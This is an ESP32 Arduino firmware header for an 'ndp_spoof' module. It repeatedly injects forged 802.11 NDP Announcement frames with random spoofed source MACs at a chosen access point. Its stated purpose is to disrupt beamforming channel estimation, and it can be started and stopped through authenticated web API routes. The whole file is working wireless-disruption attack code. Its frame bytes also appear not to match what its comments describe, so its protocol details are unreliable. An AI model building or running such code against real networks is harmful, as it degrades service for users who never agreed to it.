#pragma once
// ndp_spoof.h — NDP (Null Data Packet) Announcement injection.
// Sends NDP Announcement frames to probe AP sounding capabilities and
// disrupt channel estimation for beamforming sessions.
// Prefix: ndps_

#include <Arduino.h>
#include <WiFi.h>
#include <esp_wifi.h>
#include "frames.h"
#include "module.h"
#include "safety.h"

static bool ndps_running = false;
static TaskHandle_t ndps_task = nullptr;
static volatile uint32_t ndps_errors = 0;
static uint8_t ndps_bssid[6];
static uint8_t ndps_sta[6];
static uint8_t ndps_ch = 0;
static uint32_t ndps_sent = 0;

static String ndps_get(const String &q, const char *k) {
  int i = q.indexOf(String(k) + "=");
  if (i < 0)
    return "";
  i += strlen(k) + 1;
  int e = q.indexOf('&', i);
  return q.substring(i, e < 0 ? q.length() : e);
}

// VHT/HE NDP Announcement: action frame (category=21 VHT, action=0)
static size_t ndps_build_ndp_announce(uint8_t *buf, const uint8_t *dst, const uint8_t *src,
                                      uint8_t sounding_dialog_token, uint8_t num_sta) {
  uint8_t *p = buf;
  *p++ = 0xd4;
  *p++ = 0x00;
  *p++ = 0x3a;
  *p++ = 0x01;
  memcpy(p, dst, 6);
  p += 6;
  memcpy(p, src, 6);
  p += 6;
  memcpy(p, dst, 6);
  p += 6;
  *p++ = 0x00;
  *p++ = 0x00;

  *p++ = 0x15;  // category: VHT
  *p++ = 0x00;  // action: NDP Announcement
  // Sounding Dialog Token: upper 6 bits = token, bits 1-0 = Feedback Type (00=SU)
  *p++ = (uint8_t)((sounding_dialog_token << 2) | 0x00);

  // STA Info list (one entry per targeted STA)
  for (uint8_t i = 0; i < num_sta; i++) {
    // STA Info: AID(12) + Feedback Type + NC Index
    uint16_t sta_info = (uint16_t)((0x001 & 0x0fff) | (0 << 12) | (i << 13));
    *p++ = (uint8_t)(sta_info & 0xff);
    *p++ = (uint8_t)(sta_info >> 8);
  }

  return (size_t)(p - buf);
}

static void ndps_run(void *) {
  uint8_t frame[64];
  uint8_t token = 1;
  ndps_errors = 0;

  while (ndps_running) {
    if (!safety_rate_ok(1)) {
      vTaskDelay(pdMS_TO_TICKS(50));
      continue;
    }

    uint8_t rnd_src[6];
    esp_fill_random(rnd_src, 6);
    rnd_src[0] = (rnd_src[0] & 0xfe) | 0x02;

    size_t n = ndps_build_ndp_announce(frame, ndps_bssid, rnd_src, token++, 1);
    if (token > 63)
      token = 1;

    esp_err_t err = esp_wifi_80211_tx(WIFI_IF_AP, frame, n, false);
    if (err == ESP_OK)
      ndps_sent++;
    else if (++ndps_errors == 1)
      Serial.printf("[ndp_spoof] TX: %s\n", esp_err_to_name(err));

    vTaskDelay(pdMS_TO_TICKS(10));
  }
  ndps_task = nullptr;
  vTaskDelete(nullptr);
}

static bool ndps_start(const String &q) {
  String bs = ndps_get(q, "bssid");
  if (bs.length() != 17)
    return false;
  unsigned _b[6] = {0};
  if (sscanf(bs.c_str(), "%x:%x:%x:%x:%x:%x", &_b[0], &_b[1], &_b[2], &_b[3], &_b[4], &_b[5]) != 6)
    return false;
  for (int i = 0; i < 6; i++)
    ndps_bssid[i] = (uint8_t)_b[i];
  String ch = ndps_get(q, "ch");
  if (ch.length())
    ndps_ch = ch.toInt();
  if (ndps_ch)
    esp_wifi_set_channel(ndps_ch, WIFI_SECOND_CHAN_NONE);
  ndps_sent = 0;
  ndps_errors = 0;
  ndps_running = true;
  xTaskCreate(ndps_run, "ndp_spoof", 4096, nullptr, 5, &ndps_task);
  return true;
}

static void ndps_stop() {
  ndps_running = false;
}

static void ndps_routes() {
  extern WebServer server;
  server.on("/api/ndp_spoof/start", HTTP_POST, []() {
    if (!auth_check()) {
      auth_reject();
      return;
    }
    String q;
    for (int i = 0; i < server.args(); i++) {
      if (i)
        q += '&';
      q += server.argName(i) + '=' + server.arg(i);
    }
    bool ok = tool_start("ndp_spoof", q);
    server.send(200, "application/json", ok ? "{\"ok\":1}" : "{\"ok\":0,\"err\":\"busy\"}");
  });
  server.on("/api/ndp_spoof/stop", HTTP_POST, []() {
    if (!auth_check()) {
      auth_reject();
      return;
    }
    tool_stop("ndp_spoof");
    server.send(200, "application/json", "{\"ok\":1}");
  });
  server.on("/api/ndp_spoof/status", HTTP_GET, []() {
    if (!auth_check()) {
      auth_reject();
      return;
    }
    server.send(
        200, "application/json",
        "{\"running\":" + String(ndps_running ? 1 : 0) + ",\"sent\":" + String(ndps_sent) + "}");
  });
}
